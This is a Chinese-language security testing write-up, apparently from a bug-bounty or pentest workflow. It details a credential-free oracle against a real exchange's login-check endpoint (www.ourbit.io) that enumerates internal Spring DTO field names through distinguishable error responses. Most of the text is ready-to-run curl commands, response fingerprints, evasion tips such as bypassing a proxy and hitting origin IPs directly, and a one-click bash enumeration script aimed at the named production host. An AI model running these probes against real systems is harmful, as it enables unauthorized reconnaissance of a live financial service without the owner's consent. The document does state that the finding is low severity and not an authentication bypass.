# Ourbit /ucenter/api/mix_login_check：零凭据触达 Spring 绑定层 + 数组语法二值枚举 DTO 字段

## 适用面 / 原理

白标交易所用户中心把「混合登录校验」挂在 `/ucenter/api/mix_login_check`。该端点的处理顺序是：

1. **Spring MVC 参数绑定**（`@ModelAttribute` / 命令对象，form-urlencoded）
2. 业务参数校验层 → 不满足则回 `code:33333 / "Parameter error"`（54B）
3. **会话门** → 不满足则回 `code:11212 / "Your login has timed out, please log in again"`（84B）

鉴权（会话门）排在参数绑定**之后**，因此零 Cookie / 零 Token 也能把请求送进 binder。
利用点在于：**binder 对「类型不匹配」和「字段不存在」给出两种可分辨的兜底响应**。

- 字段真实属于该端点 DTO，且传数组语法 `X[0]=true` ⇒ 目标属性是标量，绑定失败 ⇒ 异常被兜底为 `500 / 51B`
- 字段不属于该 DTO ⇒ binder 静默忽略 ⇒ 落到参数层兜底 `33333 / 54B`

两态字节互斥、md5 不同、可重复，构成稳定的**字段名存在性二值 oracle**（无需凭据）。
同法可确认该端点的真实字段集为 `{password, judgeToken}` —— 注意 `inviteCode` 落 54B 档，**不是**本端点字段（静态推断易错，必须实测）。

## 前置条件

- 零账号、零 Cookie、零 Token、零签名头
- **必须 `curl --noproxy '*'` 直连**：该 vhost 对平台 mitmproxy 出口 TLS 断连，走代理 = 全假阴性
- 请求头固定：`Accept: application/json` + `language: en-US`
- **body 载体必须是 `application/x-www-form-urlencoded`**（数组语法只在 form 载体生效；JSON 载体对本端点全无效，`{}` / `{"password":"x"}` / `{"password":[true]}` 恒 54B `33333`）
- 串行 ≥1s

## 第 0 步：先建基线（否则无法归因）

```bash
B='https://www.ourbit.io'; P='/ucenter/api/mix_login_check'
H=(-H 'Accept: application/json' -H 'language: en-US' -H 'Content-Type: application/x-www-form-urlencoded')

curl -sS --noproxy '*' -X POST "$B$P" "${H[@]}" --data '' -w ' [%{http_code} %{size_download}B]\n'
# → 200 | 54B {"success":false,"code":33333,"msg":"Parameter error"}
```

空 body 就应该是 54B `33333`。若空 body 拿到 401 裸信封或 4xx，说明该实例网关策略不同，本结论不成立。

## 第 1 步：字段存在性 oracle（核心正向判据）

```bash
curl -sS --noproxy '*' -X POST "$B$P" "${H[@]}" --data 'password[0]=true'    -w ' [%{http_code} %{size_download}B]\n'
# → 200 | 51B {"success":false,"code":500,"msg":"Internal Error"}   md5=d609e3aebc5edd253f3fbdb502e7c06e

curl -sS --noproxy '*' -X POST "$B$P" "${H[@]}" --data 'judgeToken[0]=true'  -w ' [%{http_code} %{size_download}B]\n'
# → 同上，逐字节同 md5（真实字段）

curl -sS --noproxy '*' -X POST "$B$P" "${H[@]}" --data 'inviteCode[0]=true'  -w ' [%{http_code} %{size_download}B]\n'
curl -sS --noproxy '*' -X POST "$B$P" "${H[@]}" --data 'zzzQrandom[0]=true'  -w ' [%{http_code} %{size_download}B]\n'
# → 均 200 | 54B {"success":false,"code":33333,"msg":"Parameter error"}  md5=02a66cfac650325955789b74accc2c65（非本端点字段）
```

**判读表**

| 响应 | 字节 | 含义 |
|---|---|---|
| `code:500 Internal Error` | 51B | 字段**真实存在**，标量属性被数组语法撑爆，异常兜底 |
| `code:33333 Parameter error` | 54B | 字段**不存在**（静默忽略）或未满足参数层 |
| `code:11212 login has timed out` | 84B | 两字段均非空，越过绑定层落会话门 |

必须同时跑「真实字段」与「必不存在对照」两条，**两态 md5 必须不同**才成立。枚举 DTO 时逐个候选字段 × 2 次，并始终夹一条 `zzzQrandom[0]=true` 做阴性对照。

## 第 2 步：11212 会话门只判非空、不验内容

```bash
curl -sS --noproxy '*' -X POST "$B$P" "${H[@]}" --data 'password=junk&judgeToken=1' -w ' [%{http_code} %{size_download}B]\n'
# → 200 | 84B {"success":false,"code":11212,"msg":"Your login has timed out, please log in again"}
#   md5=d88381237ac739f7df1688fc23538627

curl -sS --noproxy '*' -X POST "$B$P" "${H[@]}" --data 'password=junk'   -w ' [%{http_code} %{size_download}B]\n'
curl -sS --noproxy '*' -X POST "$B$P" "${H[@]}" --data 'judgeToken=1'     -w ' [%{http_code} %{size_download}B]\n'
# → 均回落 200 | 54B | 33333
```

单变量消融（全部为 84B / 同 md5，逐字节相同）：

- `password=!!!!`（非法 base64）、`password=junk`（非密文）、用他人账号派生的 AES-GCM 密文 —— 无分叉
- `judgeToken` 取 `1` / 32 hex / UUID / `../etc/passwd` / 1000 字符 / `null` / `0` / `false` —— 无分叉
- Ucenter-Via ∈ {无, H5, TG, APP, ios, android} 六支 —— 无分叉（**与 login_v2 的 555 层、login/validation 的 99999 层不共用**）
- `captcha-token`（缺省/空/垃圾）、`x-ourbit-sign`（现算合法 vs 随机 32hex）、Cookie `u_id` / `OURBIT-TOKEN`、`ucenter-token`、`Authorization: Bearer` —— 全无分叉

⇒ 该门既不校验密文能否解密、也不校验 judgeToken 真伪与格式、也不与任何 account 绑定，
**不能**作为「账号存在 vs 不存在」或「口令对 vs 错」的判别器，也无法被推平。打之前先读这条，别把 11212 当 oracle 用。

## 第 3 步：区分应用层与网关层（排除伪 200）

```bash
curl -sS --noproxy '*' "$B$P" -H 'Accept: application/json' -H 'language: en-US' -w ' [%{http_code} %{size_download}B]\n'
# → 200 | 71B {"success":false,"code":500,"msg":"Request method 'GET' not supported"}
```

Spring 方法分支先于鉴权生效并回吐框架原文 ⇒ 上述 200 来自源站应用层，不是 CDN/网关的统一拦截页。

## 失败 / 假阴性排查

| 现象 | 原因 |
|---|---|
| 一切 body 都回 54B `33333` | 用了 JSON 载体，或漏了 `Content-Type: application/x-www-form-urlencoded` |
| `curl: (35)` / TLS EOF / 空响应 | 走了平台 mitm 代理，改 `--noproxy '*'` |
| 真实字段与对照字段 md5 相同 | 该实例加了统一异常包装（绑定异常不再外抛），本 oracle 不成立 |
| 拿到 401 / 33B 裸信封 | 网关策略变更；若该域同时有 CloudFront 与 Cloudflare 两入口，用 `--resolve <host>:443:<origin_ip>` 换通道再验 |
| 只回 62B `_extend` 栈 | 打到遗留异常栈兜底，换路径前缀确认端点仍在 |

## 影响上限（不夸大，别升级评级）

**已成立**：① 零凭据可达应用层绑定层；② 可稳定二分内部 DTO 字段名；③ 11212 会话门只判非空（其语义在站点自身错误码字典 `/code/main/en-US.json` 中得到逐字印证）。

**未成立**：① 未取得 `code:0`、无 token/票据；② 响应头无 `Set-Cookie: OURBIT-TOKEN / u_id`、无 `data.token`；③ 不构成账号存在性 oracle 或口令验证通道；④ 未读任何账号 / 资金数据。

**结论**：这是「暴露面 + 结构泄露」类 low，不是认证绕过。用它去找真实字段名即可，别指望靠它登进去。

## 附：一键复现脚本

```bash
#!/usr/bin/env bash
# 用法: bash mix_login_check_oracle.sh [host]
HOST="${1:-www.ourbit.io}"; B="https://$HOST"; P="/ucenter/api/mix_login_check"
HH=(-H 'Accept: application/json' -H 'language: en-US' -H 'Content-Type: application/x-www-form-urlencoded')
hit(){ # $1=字段名
  out=$(curl -sS --noproxy '*' -m 25 -X POST "$B$P" "${HH[@]}" --data "$1[0]=true" -w '|%{size_download}')
  sz=${out##*|}; body=${out%|*}
  code=$(printf '%s' "$body" | grep -oE '"code":[0-9]+' | cut -d: -f2)
  if [ "$code" = "500" ] && [ "$sz" = "51" ]; then echo "  [TRUE ] $1 (51B/500)";
  elif [ "$code" = "33333" ] && [ "$sz" = "54" ]; then echo "  [false] $1 (54B/33333)";
  else echo "  [?????] $1 (${sz}B/code=$code) -> 该实例兜底不同，结论不可用"; fi
  sleep 1.1
}
echo "== 阴性对照（必须为 false）"; hit zzzQrandom
echo "== 候选字段"; for f in password judgeToken inviteCode username email account code; do hit "$f"; done
```